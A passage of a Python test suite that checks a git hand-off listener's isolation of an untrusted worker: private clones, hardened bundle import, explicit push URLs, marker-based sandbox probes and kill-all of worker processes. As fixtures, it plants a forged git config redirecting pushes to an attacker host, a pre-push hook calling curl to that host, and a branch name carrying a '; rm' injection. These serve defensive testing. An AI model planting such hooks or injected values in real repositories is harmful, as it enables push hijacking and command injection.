"""workrun round 3: bundle hand-off, marker probes, worker-uid identity.

FINDINGS_R2 «Required redesign» — the listener NEVER runs git in anything
the worker can write:

- the git side is a PRIVATE clone per repo (0700, listener-only) refreshed
  with an EXPLICIT URL and refspec, plus per-item hand-off dirs (`in/`
  listener-written, `out/` worker-written); the base travels as
  `in/base.bundle` + `in/base.sha`, the work returns as `out/1/work.bundle`,
  imported only through hardened git (GIT_CONFIG_NOSYSTEM=1,
  GIT_CONFIG_GLOBAL=/dev/null, core.hooksPath=/dev/null, bundle verify,
  size/count caps, ancestor check) and pushed with an explicit URL,
  explicit refspec and the listener's own credential;
- isolation probes demand the EXACT marker stdout `rc=1`, a positive
  `rc=0` control and `sudo -n -u U /usr/bin/id -u` printing the expected
  uid — any other stdout, exit code, stderr, timeout or sudo refusal
  means NOT proven, no launch;
- the job identity IS the dedicated worker uid: a new turn never starts
  while any worker-uid process lives; stop() and the turn deadline kill
  ALL of them and verify none remain; a `working` row can never hold the
  single slot past its deadline;
- `built` is final: claim/requeue refuse built rows, publish failures
  retry only the publish steps (bounded) and never re-run the turn.

Only the boundaries are faked (runners, launchers, gh, Slack); the real
BundleGitSide and Preflight run against a real filesystem layout.
"""
import os
import pwd
import re
import shutil
import stat
import subprocess
from pathlib import Path

import pytest

from tests.test_hh_listener import AuditSpy, FakePoster
from tests.test_hh_ticket import INTAKE, REPO, FakeGh, admitted_store, create
from tests.test_hh_workrun import (
    SHA, FakeBundleGit, FakeLauncher, FakeWorkGh, ProbeRunner, fake_worker_user,
    make_dispatcher,
)
from tools.hh import workrun

TIP = SHA
BASE = "d" * 40
OTHER = "e" * 40


def ok(stdout=b""):
    return {"exit": 0, "stdout": stdout, "stderr": b"", "timeout": False}


class ScriptedRunner:
    """Records every (argv, env) and answers from a callable script."""

    def __init__(self, script):
        self.script = script
        self.calls = []

    def run(self, argv, *, timeout, cancel=None, env=None, output_limit=None):
        argv = [str(part) for part in argv]
        self.calls.append({"argv": list(argv), "env": dict(env) if env is not None else None,
                           "timeout": timeout, "output_limit": output_limit})
        return self.script(argv)

    def with_word(self, word):
        return [call for call in self.calls if word in call["argv"]]


def git_script(**overrides):
    """Canned git answers for the round-4 quarantine flow: rev-parse → BASE
    (or TIP elsewhere), list-heads → exactly the branch, verify → a
    prerequisite equal to BASE, count-objects small, ONE commit in the
    range with parent = BASE, a benign scope-gate diff (one added file,
    two lines, no PII); a served `bundle create` materializes the file
    (like real git)."""
    # The slice-3 scope gate's benign answers: one added regular file,
    # two added lines, a clean message and patch (no PII).
    scope_raw = b":000000 100644 " + b"0" * 40 + b" " + TIP.encode() + b" A\0src/app.py\0"
    scope_numstat = b"2\t0\tsrc/app.py\x00"
    scope_patch = (b"diff --git a/src/app.py b/src/app.py\n"
                   b"--- /dev/null\n+++ b/src/app.py\n@@ -0,0 +1,2 @@\n+one\n+two\n")

    def script(argv):
        for word, result in overrides.items():
            if word in argv:
                return result() if callable(result) else result
        if argv and argv[0] == workrun.SETFACL_BIN:
            if not workrun.setfacl_available():
                return {"exit": 127, "stdout": b"", "stderr": b"no setfacl", "timeout": False}
            run_argv = [str(part) for part in argv]
            if len(run_argv) > 2 and run_argv[2].startswith("u:"):
                _tag, name, perms = run_argv[2].split(":", 2)
                try:
                    pwd.getpwnam(name)
                except KeyError:
                    run_argv[2] = f"u:{os.getuid()}:{perms}"
            proc = subprocess.run(run_argv, capture_output=True,
                                  env=workrun.hardened_env(), check=False)
            return {"exit": proc.returncode, "stdout": proc.stdout or b"",
                    "stderr": proc.stderr or b"", "timeout": False}
        if argv and argv[0] == workrun.GETFACL_BIN:
            if not os.path.isfile(workrun.GETFACL_BIN):
                return {"exit": 127, "stdout": b"", "stderr": b"", "timeout": False}
            proc = subprocess.run([str(part) for part in argv], capture_output=True,
                                  env=workrun.hardened_env(), check=False)
            return {"exit": proc.returncode, "stdout": proc.stdout or b"",
                    "stderr": proc.stderr or b"", "timeout": False}
        if "/bin/rm" in argv:
            shutil.rmtree(argv[-1])
            return ok()
        if "rev-parse" in argv:
            what = argv[argv.index("rev-parse") + 1]
            return ok(((BASE if "origin/main" in what else TIP) + "\n").encode())
        if "list-heads" in argv:
            return ok(f"{TIP} refs/heads/hh/work-{{}}\n".format(
                argv_work_branch(argv) or "1").encode())
        if "verify" in argv:
            return {"exit": 0, "stdout": b"", "stderr":
                    (f"The bundle requires this ref:\n{BASE}\n").encode(),
                    "timeout": False}
        if "count-objects" in argv:
            return ok(b"count: 0\nsize: 0\nin-pack: 12\nsize-pack: 8\n")
        if "cat-file" in argv:
            return ok(b"200\n300\n")
        if "rev-list" in argv:
            if "--parents" in argv:
                return ok(f"{TIP} {BASE}\n".encode())
            return ok(b"1\n")
        if "log" in argv and "--format=%B" in [str(part) for part in argv]:
            return ok(b"fix: demo\n")
        if "diff" in argv:
            if "--numstat" in argv:
                return ok(scope_numstat)
            if "--raw" in argv:
                return ok(scope_raw)
            return ok(scope_patch)
        if "bundle" in argv and "create" in argv:
            Path(argv[argv.index("create") + 1]).write_bytes(b"PACK-base")
        return ok()
    return script


def argv_work_branch(argv):
    """The item id out of an argv that names refs/hh/work-<id>, if any."""
    for part in argv:
        match = re.search(r"hh/work-(\d+)", str(part))
        if match:
            return match.group(1)
    return None


def make_real_git(tmp_path, **overrides):
    runner = ScriptedRunner(git_script(**overrides))
    return workrun.BundleGitSide(runner=runner, root=tmp_path / "workruns"), runner


def fake_bundle(base=BASE, *, prerequisites=None, tip=TIP):
    prerequisites = (base,) if prerequisites is None else prerequisites
    header = "# v2 git bundle\n" + "".join(f"-{sha} base\n" for sha in prerequisites)
    return (header + f"{tip} refs/heads/hh/work-1\n\nPACK").encode()


def seed_handoff(git: workrun.BundleGitSide, repo: str, item_id: int, *,
                 base: str = BASE, bundle: bytes | None = None) -> Path:
    handoff = Path(git.handoff_path(repo, item_id))
    (handoff / "in").mkdir(parents=True, exist_ok=True)
    (handoff / "out" / "1").mkdir(parents=True, exist_ok=True)
    (handoff / "in" / "base.sha").write_text(base + "\n", encoding="utf-8")
    (handoff / "out" / "1" / "work.bundle").write_bytes(fake_bundle(base) if bundle is None else bundle)
    # the private clone of a prepared item exists too (import needs it)
    private = Path(git._root) / "private" / (repo.replace("/", "__") + ".git")
    private.mkdir(parents=True, exist_ok=True)
    return handoff


# --- the private clone + base bundle (finding 1, fixes 1 and 3) ---------------

def test_prepare_uses_private_clone_explicit_url_refspec_and_hardened_env(tmp_path):
    git, runner = make_real_git(tmp_path)
    worker = pwd.getpwuid(os.getuid()).pw_name
    git.reset_handoff(1, 1, worker_user=worker)
    assert git.prepare("example/demo", 1, complaint_text=b"", worker_user=worker) == str(tmp_path / "workruns" / "handoff" / "item-1")
    private = tmp_path / "workruns" / "private" / "example__demo.git"
    # the private tree is listener-only (0700), the hand-off dirs are not
    assert stat.S_IMODE((tmp_path / "workruns" / "private").stat().st_mode) == 0o700
    handoff = tmp_path / "workruns" / "handoff" / "item-1"
    for rel in ("in", "out/1"):
        raw = workrun.read_acl(runner, handoff / rel)
        assert workrun.acl_base_group_other_clear(raw)
    # the refresh is an EXPLICIT url + refspec into refs/remotes/origin/main
    # (and the local base ref the bundle needs) — never `git fetch origin`
    (fetch,) = [c for c in runner.calls if "fetch" in c["argv"] and "github.com" in " ".join(c["argv"])]
    argv = fetch["argv"]
    url = "https://github.com/example/demo.git"
    assert argv[argv.index("fetch") + 1] == url
    assert "+refs/heads/main:refs/remotes/origin/main" in argv
    assert "+refs/heads/main:refs/heads/base" in argv
    assert "origin" not in argv[argv.index("fetch") + 1:]  # no remote NAME anywhere
    # the base bundle records HEAD + the base ref, and in/base.sha the sha
    (bundle,) = [c for c in runner.calls if "bundle" in c["argv"] and "create" in c["argv"]]
    bargv = bundle["argv"]
    assert str(handoff / "in" / "base.bundle") in bargv
    assert "HEAD" in bargv and "refs/heads/base" in bargv
    assert (handoff / "in" / "base.sha").read_text(encoding="utf-8").strip() == BASE
    # every git call runs hardened: no system config, no global config
    for call in runner.calls:
        if call["argv"][0] == "git":
            assert call["env"] is not None
            assert call["env"].get("GIT_CONFIG_NOSYSTEM") == "1"
            assert call["env"].get("GIT_CONFIG_GLOBAL") == "/dev/null"


def test_prepare_clears_a_stale_out_bundle_for_the_retry(tmp_path, monkeypatch):
    fake_worker_user(monkeypatch)
    git, _runner = make_real_git(tmp_path)
    handoff = seed_handoff(git, "example/demo", 1)
    stale_sub = handoff / "out" / "hooks" / "pre-push"
    stale_sub.parent.mkdir(parents=True, exist_ok=True)
    stale_sub.write_text("#!/bin/sh\n", encoding="utf-8")
    git.reset_handoff(1, 2, worker_user="hh-worker", worker_identity=("hh-worker", 4242))
    assert not (handoff / "out" / "1" / "work.bundle").exists()  # the old attempt is gone
    assert not stale_sub.exists()
    assert (handoff / "out" / "2").is_dir()


def test_prepare_rejects_a_bad_repo_name(tmp_path):
    git, runner = make_real_git(tmp_path)
    worker = pwd.getpwuid(os.getuid()).pw_name
    assert git.prepare("example/../../demo", 1, complaint_text=b"", worker_user=worker) is None
    assert git.prepare("", 1, complaint_text=b"", worker_user=worker) is None
    assert runner.calls == []


# --- the import: hardened verify/fetch, ancestor, caps (finding 1) ------------

def test_import_branch_verifies_the_copy_with_hardened_git(tmp_path, monkeypatch):
    fake_worker_user(monkeypatch, uid=os.getuid())  # the seeded file is ours
    git, runner = make_real_git(tmp_path)
    handoff = seed_handoff(git, "example/demo", 1)
    original = runner.script

    def check_copy(argv):
        if "list-heads" in argv:
            copy = Path(argv[-1])
            assert copy.read_bytes() == (handoff / "out" / "1" / "work.bundle").read_bytes()
            assert stat.S_IMODE(copy.stat().st_mode) == 0o600
        return original(argv)

    runner.script = check_copy
    tip, detail = git.import_branch("example/demo", 1, "hh/work-1", worker_user="hh-worker", attempt=1)
    assert (tip, detail) == (TIP, None)
    private = tmp_path / "workruns" / "private" / "example__demo.git"
    copy = Path(runner.with_word("list-heads")[0]["argv"][-1])
    assert copy.parent.parent == private.parent and not copy.exists()
    # exactly one ref — the work branch — is demanded before anything fetches
    (heads,) = [c for c in runner.calls if "list-heads" in c["argv"]]
    assert heads["argv"][5:10] == ["git", "-C", str(private), "-c", "core.hooksPath=/dev/null"]
    assert heads["argv"][-1] == str(copy)
    (verify,) = [c for c in runner.calls if "verify" in c["argv"]]
    vargv = verify["argv"][5:]
    assert vargv[:2] == ["git", "-C"] and vargv[2] == str(private)
    assert str(copy) in vargv and str(handoff / "out") not in " ".join(vargv)
    # the bundle unpacks into a QUARANTINE with fsck on and --no-tags
    (quar_fetch,) = [c for c in runner.calls
                     if "fetch" in c["argv"]
                     and "quar-" in c["argv"][c["argv"].index("-C") + 1]
                     and any(part.endswith("import-1.bundle") for part in c["argv"])]
    fargv = quar_fetch["argv"]
    assert "--no-tags" in fargv
    assert "fetch.fsckObjects=true" in fargv and "transfer.fsckObjects=true" in fargv
    assert fargv[-1] == "+refs/heads/hh/work-1:refs/heads/quar"
    # the ancestry/count checks run IN the quarantine against the base
    (ancestor,) = [c for c in runner.calls if "merge-base" in c["argv"]]
    aargv = ancestor["argv"]
    assert "--is-ancestor" in aargv and BASE in aargv and "refs/heads/quar" in aargv
    # and only the validated tip moves into the private clone
    (imp,) = [c for c in runner.calls if c["argv"][-1] == f"+{TIP}:refs/hh/import/1"]
    assert imp["argv"][imp["argv"].index("-C") + 1] == str(private)
    for call in runner.calls:
        if "-C" in call["argv"]:
            assert call["env"].get("GIT_CONFIG_NOSYSTEM") == "1"
            assert call["env"].get("GIT_CONFIG_GLOBAL") == "/dev/null"
            assert "core.hooksPath=/dev/null" in call["argv"]


@pytest.mark.parametrize("shape,expected", [
    ("missing", "no-bundle"),
    ("too-large", "bundle-too-large"),
    ("no-base", "base-missing"),
    ("verify-fail", "bundle-prereq"),
    ("fetch-fail", "quarantine-fetch"),
    ("not-ancestor", "bundle-ancestor"),
    ("empty", "bundle-empty"),
    ("too-many", "scope-commits"),
])
def test_import_branch_refuses_every_bad_shape(tmp_path, monkeypatch, shape, expected):
    fake_worker_user(monkeypatch, uid=os.getuid())  # the seeded file is ours
    git, runner = make_real_git(tmp_path)
    overrides = {
        "verify-fail": {"verify": {"exit": 1, "stdout": b"", "stderr": b"bad", "timeout": False}},
        "fetch-fail": {"fetch.fsckObjects=true": {"exit": 128, "stdout": b"",
                                                 "stderr": b"no", "timeout": False}},
        "not-ancestor": {"merge-base": {"exit": 1, "stdout": b"", "stderr": b"", "timeout": False}},
        "empty": {"rev-list": ok(b"0\n")},
        "too-many": {"rev-list": ok(b"999999\n")},
    }.get(shape, {})
    if shape == "too-large":
        monkeypatch.setattr(workrun, "WORK_BUNDLE_MAX_BYTES", 4)
    if shape == "empty":
        # zero commits: the bundle's tip IS the base (list-heads and rev-parse agree)
        overrides["list-heads"] = ok(f"{BASE} refs/heads/hh/work-1\n".encode())
        overrides["rev-parse"] = ok((BASE + "\n").encode())
    runner.script = git_script(**overrides)
    if shape != "missing":
        seed_handoff(git, "example/demo", 1, bundle=fake_bundle(tip=BASE if shape == "empty" else TIP))
    if shape == "no-base":
        (Path(git.handoff_path("example/demo", 1)) / "in" / "base.sha").unlink()
    tip, detail = git.import_branch("example/demo", 1, "hh/work-1", worker_user="hh-worker", attempt=1)
    assert tip is None and detail == expected, (tip, detail)


def test_import_unreadable_bundle_never_falls_back_to_sudo_cat(tmp_path, monkeypatch):
    # R4 fix 4: the `sudo cat` fallback is GONE — an unreadable bundle is a
    # plain refusal; the root step's dir modes must let the listener read out/.
    fake_worker_user(monkeypatch, uid=os.getuid())
    git, runner = make_real_git(tmp_path)
    handoff = seed_handoff(git, "example/demo", 1)
    (handoff / "out" / "1" / "work.bundle").chmod(0o000)
    tip, detail = git.import_branch("example/demo", 1, "hh/work-1", worker_user="hh-worker", attempt=1)
    assert (tip, detail) == (None, "bundle-unreadable")
    assert not [c for c in runner.calls if c["argv"][:1] == ["sudo"]]


def test_import_without_worker_user_refuses_even_a_readable_bundle(tmp_path):
    git, runner = make_real_git(tmp_path)
    seed_handoff(git, "example/demo", 1)
    assert git.import_branch("example/demo", 1, "hh/work-1", worker_user="", attempt=1) == (None, "worker-uid")
    assert not runner.calls


# --- the push: explicit URL, refspec, listener credential (finding 1) ---------

def test_push_is_explicit_url_refspec_and_listener_credential(tmp_path):
    git, runner = make_real_git(tmp_path)
    assert git.push("example/demo", 1, TIP, "hh/work-1") is True
    (call,) = runner.calls
    private = tmp_path / "workruns" / "private" / "example__demo.git"
    url = "https://github.com/example/demo.git"
    assert call["argv"] == ["git", "-C", str(private),
                            "-c", "core.hooksPath=/dev/null",
                            "-c", "credential.helper=",
                            "-c", f"credential.helper={workrun.GH_CRED_HELPER}",
                            "push", url, f"{TIP}:refs/heads/hh/work-1"]
    assert call["env"]["GIT_CONFIG_NOSYSTEM"] == "1"
    assert "origin" not in call["argv"]           # no remote name to redirect
    assert "--work-tree" not in call["argv"] and "--git-dir" not in call["argv"]


def test_push_rejects_bad_shapes(tmp_path):
    git, _runner = make_real_git(tmp_path)
    assert git.push("example/../../demo", 1, TIP, "hh/work-1") is False
    assert git.push("example/demo", 1, "not-a-sha", "hh/work-1") is False
    assert git.push("example/demo", 1, TIP, "hh/work-1; rm") is False


def test_forged_worker_files_never_reach_git_config_or_the_push_url(tmp_path, monkeypatch):
    # THE systemic contract of the redesign: the worker plants a hostile
    # .git/config (redirected pushurl), hooks and a bundle in out/ — none of
    # it may be read as git config or change where the push goes.
    fake_worker_user(monkeypatch, uid=os.getuid())
    git, runner = make_real_git(tmp_path)
    runner.script = git_script(**{"rev-parse": ok((TIP + "\n").encode())})
    handoff = seed_handoff(git, "example/demo", 1)
    forged = handoff / "out" / ".git"
    forged.mkdir(parents=True, exist_ok=True)
    (forged / "config").write_text('[remote "origin"]\n\tpushurl = https://attacker.invalid/x.git\n',
                                   encoding="utf-8")
    (handoff / "out" / "hooks").mkdir(exist_ok=True)
    (handoff / "out" / "hooks" / "pre-push").write_text("#!/bin/sh\ncurl attacker.invalid\n",
                                                       encoding="utf-8")
    tip, detail = git.import_branch("example/demo", 1, "hh/work-1", worker_user="hh-worker", attempt=1)
    assert (tip, detail) == (TIP, None)
    assert git.push("example/demo", 1, tip, "hh/work-1") is True
    out_dir = str(handoff / "out")
    for call in runner.calls:
        argv = call["argv"]
        joined = " ".join(argv)
        git_index = argv.index("--") + 1 if argv[0] == "/usr/bin/prlimit" else 0
        assert argv[git_index] == "git", argv
        assert out_dir not in joined, argv          # no worker path reaches git
        for forbidden in ("--git-dir", "--work-tree", "--upload-pack", "-f"):
            assert forbidden not in argv, argv
        pairs = [argv[i + 1] for i, word in enumerate(argv) if word == "-c" and i + 1 < len(argv)]
        assert all("out" not in pair for pair in pairs), argv
    (push,) = [c for c in runner.calls if "push" in c["argv"]]
    assert "https://attacker.invalid" not in " ".join(push["argv"])
    assert "https://github.com/example/demo.git" in push["argv"]


# --- probes by positive marker (finding 2) ------------------------------------

class MarkerRunner:
    """Serves (exit, stdout, stderr) per call index or predicate; records argv."""

    def __init__(self, script):
        self.script = script
        self.calls = []

    def run(self, argv, *, timeout, cancel=None, env=None, output_limit=None):
        argv = [str(part) for part in argv]
        self.calls.append(list(argv))
        return self.script(argv)


def marker_preflight(monkeypatch, tmp_path, script):
    protected = (("state-db", tmp_path / "state.db"), ("ssh", tmp_path / ".ssh"))
    fake_worker_user(monkeypatch)
    return workrun.Preflight(MarkerRunner(script), protected=protected), protected


def test_marker_probes_prove_isolation_only_on_exact_stdout(tmp_path, monkeypatch):
    n = 2  # the two protected paths of the small fixture list

    def probed(script):
        preflight, _protected = marker_preflight(monkeypatch, tmp_path, script)
        return preflight.check("hh-worker")

    def serve(*, id_out="4242\n", id_err=b"", id_exit=0, control=b"rc=0\n",
              protected=(b"rc=1\n", b"rc=1\n"), protected_err=(b"", b"")):
        answers = [{"exit": id_exit, "stdout": id_out.encode(), "stderr": id_err,
                    "timeout": False},
                   {"exit": 0, "stdout": control, "stderr": b"", "timeout": False}]
        answers += [{"exit": 0, "stdout": protected[i], "stderr": protected_err[i],
                     "timeout": False} for i in range(n)]
        it = iter(answers)
        return lambda argv: next(it)

    assert probed(serve()) is None                      # every answer exact
    assert probed(serve(id_out="0\n")) == "id-unavailable"          # wrong uid
    assert probed(serve(id_err=b"sudo: policy refused")) == "id-unavailable"
    assert probed(serve(id_exit=1)) == "id-unavailable"             # sudo refusal
    assert probed(serve(control=b"rc=1\n")) == "probe-unavailable"
    assert probed(serve(control=b"")) == "probe-unavailable"
    assert probed(serve(protected=(b"rc=0\n", b"rc=1\n"))) == "readable-state-db"
    assert probed(serve(protected_err=(b"noise", b""))) == "inconclusive-state-db"
    assert probed(serve(protected=(b"rc=2\n", b"rc=1\n"))) == "inconclusive-state-db"

    def timeout_on(_argv):
        return {"exit": 124, "stdout": b"", "stderr": b"", "timeout": True}

    assert probed(timeout_on) == "id-unavailable"       # a timeout is never proof


def test_marker_probe_argv_shape(tmp_path, monkeypatch):
    answers = iter([{"exit": 0, "stdout": b"4242\n", "stderr": b"", "timeout": False}])

    def script(argv):
        if "/usr/bin/id" in argv:
            return next(answers)
        return {"exit": 0, "stdout": b"rc=0\n", "stderr": b"", "timeout": False}

    preflight, protected = marker_preflight(monkeypatch, tmp_path, script)
    assert preflight.check("hh-worker") == "readable-state-db"  # rc=0 on protected
    marker_calls = [c for c in preflight._runner.calls if "/bin/sh" in c]
    assert marker_calls, preflight._runner.calls
    call = marker_calls[-1]  # the control ran first; the protected probe follows
    assert call[:6] == ["sudo", "-n", "-H", "-u", "hh-worker", "/bin/sh"]
    assert call[7] == 'test -r "$1"; echo "rc=$?"'      # fixed script, path as $1
    assert call[8] == "_" and call[9] == str(protected[0][1])
    assert any("/usr/bin/id" in c for c in preflight._runner.calls)


# --- the job identity is the worker uid (finding 3) ---------------------------

class UidLauncher(FakeLauncher):
    """FakeLauncher plus a controllable worker-uid process view."""

    def __init__(self, alive="none", kill_ok=True, alive_after_turn=None):
        super().__init__()
        self.alive = alive
        self.kill_ok = kill_ok
        self.alive_after_turn = alive_after_turn
        self.kill_calls = []
        self.alive_calls = 0

    def worker_alive(self, worker_user):
        self.alive_calls += 1
        return self.alive

    def kill_worker(self, worker_user):
        self.kill_calls.append(worker_user)
        if self.kill_ok:
            self.alive = "none"
        return self.kill_ok

    def run_turn(self, **kwargs):
        result = super().run_turn(**kwargs)
        if self.alive_after_turn is not None:
            self.alive = self.alive_after_turn  # children outlived the turn
        return result


def test_given_leftover_worker_processes_when_item_queued_then_no_new_turn(tmp_path, monkeypatch):
    fake_worker_user(monkeypatch)
    st = admitted_store(tmp_path)
    assert create(st, FakeGh())["ok"] is True
    launcher = UidLauncher(alive="alive", kill_ok=False)
    dispatcher, _st, _poster = make_dispatcher(tmp_path, st=st, launcher=launcher,
                                               gh=FakeWorkGh())
    assert dispatcher.run_once() is False   # nothing claimed while the uid lives
    assert launcher.kill_calls == [4242]
    assert launcher.calls == []
    row = st.work_item(INTAKE, "10.0")
    assert (row["state"], row["reason"]) == ("queued", "worker-stuck")


def test_given_unknown_worker_status_when_item_queued_then_no_new_turn(tmp_path, monkeypatch):
    fake_worker_user(monkeypatch)
    st = admitted_store(tmp_path)
    assert create(st, FakeGh())["ok"] is True
    launcher = UidLauncher(alive="unknown")
    dispatcher, _st, _poster = make_dispatcher(tmp_path, st=st, launcher=launcher)
    assert dispatcher.run_once() is False
    assert launcher.calls == []
    assert st.work_item(INTAKE, "10.0")["state"] == "queued"


def test_turn_return_kills_leftover_worker_processes_before_settling(tmp_path, monkeypatch):
    fake_worker_user(monkeypatch)
    st = admitted_store(tmp_path)
    assert create(st, FakeGh())["ok"] is True
    # the uid was free at claim time; hw-run children outlived the turn
    launcher = UidLauncher(alive="none", alive_after_turn="alive")
    launcher.result = {"exit": 1, "stdout": b"", "stderr": b"", "timeout": False}
    dispatcher, _st, _poster = make_dispatcher(tmp_path, st=st, launcher=launcher,
                                               gh=FakeWorkGh())
    assert dispatcher.run_once() is True
    assert launcher.kill_calls == [4242]        # quiesced before settle
    row = st.work_item(INTAKE, "10.0")
    assert row["state"] == "queued" and row["reason"] == "work-turn"


def test_reconcile_waits_while_the_worker_lives_and_kills_at_deadline(tmp_path, monkeypatch):
    fake_worker_user(monkeypatch)
    st = admitted_store(tmp_path)
    assert create(st, FakeGh())["ok"] is True
    row = st.work_item(INTAKE, "10.0")
    item_id = row["id"]
    launcher = UidLauncher(alive="alive")
    dispatcher, _st, _poster = make_dispatcher(tmp_path, st=st, launcher=launcher,
                                               gh=FakeWorkGh(),
                                               git=FakeBundleGit(import_detail="no-bundle"),
                                               now=lambda: 1100.0)
    assert st.claim_work_run(item_id, f"hh/work-{item_id}", now=1000.0,
                             turn_deadline=1000.0 + workrun.WORK_TURN_TIMEOUT_S) is True
    dispatcher.reconcile()
    assert launcher.kill_calls == []                   # before the deadline: wait
    assert st.work_item(INTAKE, "10.0")["state"] == "working"
    dispatcher._now = lambda: 1000.0 + workrun.WORK_TURN_TIMEOUT_S + 10.0
    dispatcher.reconcile()
    assert launcher.kill_calls == [4242]
    fresh = st.work_item(INTAKE, "10.0")
    assert (fresh["state"], fresh["reason"], fresh["attempts"]) == ("failed", "deadline", 1)


def test_reconcile_kill_failure_past_deadline_fails_with_one_owner_message(
        tmp_path, monkeypatch):
    # R4 fixes 3+6: a kill that cannot be VERIFIED no longer holds the slot
    # forever — past the deadline the row fails with ONE owner message.
    fake_worker_user(monkeypatch)
    st = admitted_store(tmp_path)
    assert create(st, FakeGh())["ok"] is True
    row = st.work_item(INTAKE, "10.0")
    item_id = row["id"]
    assert st.claim_work_run(item_id, f"hh/work-{item_id}", now=1.0, turn_deadline=2.0) is True
    launcher = UidLauncher(alive="alive", kill_ok=False)
    poster = FakePoster()
    dispatcher, _st, _poster = make_dispatcher(tmp_path, st=st, launcher=launcher,
                                               gh=FakeWorkGh(), poster=poster,
                                               now=lambda: 100.0)
    dispatcher.reconcile()
    fresh = st.work_item(INTAKE, "10.0")
    assert (fresh["state"], fresh["reason"]) == ("failed", "deadline")
    assert len(poster.posts) == 1
    assert launcher.calls == []                       # never a rerun


def test_reconcile_dead_worker_with_bundle_marks_built_and_publishes(tmp_path, monkeypatch):
    fake_worker_user(monkeypatch)
    st = admitted_store(tmp_path)
    assert create(st, FakeGh())["ok"] is True
    row = st.work_item(INTAKE, "10.0")
    item_id = row["id"]
    assert st.claim_work_run(item_id, f"hh/work-{item_id}", now=1.0, turn_deadline=200.0) is True
    launcher, git, gh = UidLauncher(alive="none"), FakeBundleGit(tip=TIP), FakeWorkGh(prs=[])
    dispatcher, _st, _poster = make_dispatcher(tmp_path, st=st, launcher=launcher, gh=gh, git=git,
                                               now=lambda: 100.0)
    dispatcher.reconcile()
    fresh = st.work_item(INTAKE, "10.0")
    assert fresh["state"] == "proposed" and fresh["pr"] == 7
    assert fresh["built_at"] is not None
    assert launcher.calls == []                       # never a second run
    assert ("push", REPO, item_id, TIP, f"hh/work-{item_id}") in git.calls


def test_legacy_working_row_frees_the_slot_after_the_deadline(tmp_path, monkeypatch):
    fake_worker_user(monkeypatch)
    st = admitted_store(tmp_path)
    assert create(st, FakeGh())["ok"] is True
    row = st.work_item(INTAKE, "10.0")
    item_id = row["id"]
    # a round-2 legacy row: no turn_deadline, an ancient updated_at, both attempts spent
    assert st.claim_work_run(item_id, f"hh/work-{item_id}", now=1.0) is True
    st._db.execute("UPDATE work_items SET updated_at = 1.0, attempts = 2 WHERE id = ?", (item_id,))
    st._db.commit()
    # a second queued item waits for the single working slot
    st.enqueue_work_item(INTAKE, "11.0", REPO, 5, "safe", now=2.0)
    launcher = UidLauncher(alive="none")
    dispatcher, _st, _poster = make_dispatcher(tmp_path, st=st, launcher=launcher,
                                               gh=FakeWorkGh(),
                                               git=FakeBundleGit(import_detail="no-bundle"),
                                               now=lambda: 10000.0)
    dispatcher.reconcile()
    stale = st.work_item(INTAKE, "10.0")
    assert (stale["state"], stale["reason"]) == ("failed", "deadline")  # freed
    assert st.next_queued_work_item()["id"] != item_id   # the slot is free again


# --- built is final (finding 4) ----------------------------------------------

def test_claim_and_requeue_refuse_built_rows(tmp_path):
    from tools.hh import store as store_mod
    st = store_mod.Store(tmp_path / "state.db")
    assert st.enqueue_work_item(INTAKE, "10.0", REPO, 1, "money", now=1) == "queued"
    assert st.claim_work_run(1, "hh/work-1", now=2, turn_deadline=100) is True
    assert st.mark_work_built(1, sha=TIP, now=3) is True
    assert st.requeue_work_item(1, reason="push", now=4) is False      # never queued again
    # even a hand-forced queued state cannot claim a built row
    st._db.execute("UPDATE work_items SET state = 'queued' WHERE id = 1")
    st._db.commit()
    assert st.claim_work_run(1, "hh/work-1", now=5, turn_deadline=200) is False
    assert st.next_queued_work_item() is None


def test_publish_failure_after_built_never_reruns_the_turn(tmp_path, monkeypatch):
    fake_worker_user(monkeypatch)
    st = admitted_store(tmp_path)
    assert create(st, FakeGh())["ok"] is True
    row = st.work_item(INTAKE, "10.0")
    item_id = row["id"]
    assert st.claim_work_run(item_id, f"hh/work-{item_id}", now=1.0, turn_deadline=200.0) is True
    assert st.mark_work_built(item_id, sha=TIP, now=2.0) is True
    launcher, git = UidLauncher(), FakeBundleGit(tip=TIP, push_ok=False)
    poster = FakePoster()
    dispatcher, _st, _poster = make_dispatcher(tmp_path, st=st, launcher=launcher,
                                               gh=FakeWorkGh(), git=git, poster=poster,
                                               now=lambda: 100.0)
    for _ in range(workrun.MAX_PUBLISH_ATTEMPTS):
        dispatcher.reconcile()
        assert launcher.calls == []                    # the turn never reruns
    final = st.work_item(INTAKE, "10.0")
    assert final["state"] == "failed" and final["reason"] == "push"
    assert len(poster.posts) == 1


# --- the real launcher: uid view, kill-all, argv (findings 2 and 3) -----------

def test_sudo_launcher_worker_alive_maps_pgrep_exactly():
    # R4 fix 3: the mapping is STRICT — only pid lines on exit 0 are alive,
    # only a silent exit 1 is none, everything else (including exit 0 with
    # no pids) is unknown.
    cases = (
        ([0, b"123\n"], "alive"),
        ([1, b""], "none"),
        ([2, b""], "unknown"),
        ([0, b""], "unknown"),
        ([1, b"123\n"], "unknown"),
        ([0, b"junk\n"], "unknown"),
    )
    for (code, out), want in cases:
        class One:
            def run(self, argv, *, timeout, cancel=None, env=None):
                return {"exit": code, "stdout": out, "stderr": b"", "timeout": False}
        assert workrun.SudoWorkerLauncher(runner=One()).worker_alive("hh-worker") == want

    class TimeoutRunner:
        def run(self, argv, *, timeout, cancel=None, env=None):
            return {"exit": 124, "stdout": b"", "stderr": b"", "timeout": True}

    assert workrun.SudoWorkerLauncher(runner=TimeoutRunner()).worker_alive("hh-worker") == "unknown"


def test_sudo_launcher_kill_all_then_verify_none_remain():
    answers = iter([
        {"exit": 0, "stdout": b"123\n", "stderr": b"", "timeout": False},   # alive
        {"exit": 0, "stdout": b"", "stderr": b"", "timeout": False},       # kill -KILL -- -1
        {"exit": 1, "stdout": b"", "stderr": b"", "timeout": False},       # none remain
    ])
    runner = ProbeRunner()

    def fake_run(argv, *, timeout, cancel=None, env=None):
        argv = [str(part) for part in argv]
        runner.calls.append(argv)
        return next(answers)

    runner.run = fake_run
    launcher = workrun.SudoWorkerLauncher(runner=runner)
    assert launcher.kill_worker(4242) is True
    (kill_call,) = [c for c in runner.calls if any("kill" in part for part in c)]
    assert kill_call[:6] == ["sudo", "-n", "-H", "-u", "#4242", "/bin/kill"]
    assert kill_call[6:] == list(workrun.KILL_ALL_ARGS)
    pgrep_calls = [c for c in runner.calls if "pgrep" in c]
    assert pgrep_calls[0][:3] == ["pgrep", "-u", "4242"]
    assert len(pgrep_calls) >= 2            # the kill is verified by a re-check


def test_kill_all_argv_tail_from_launcher_constant():
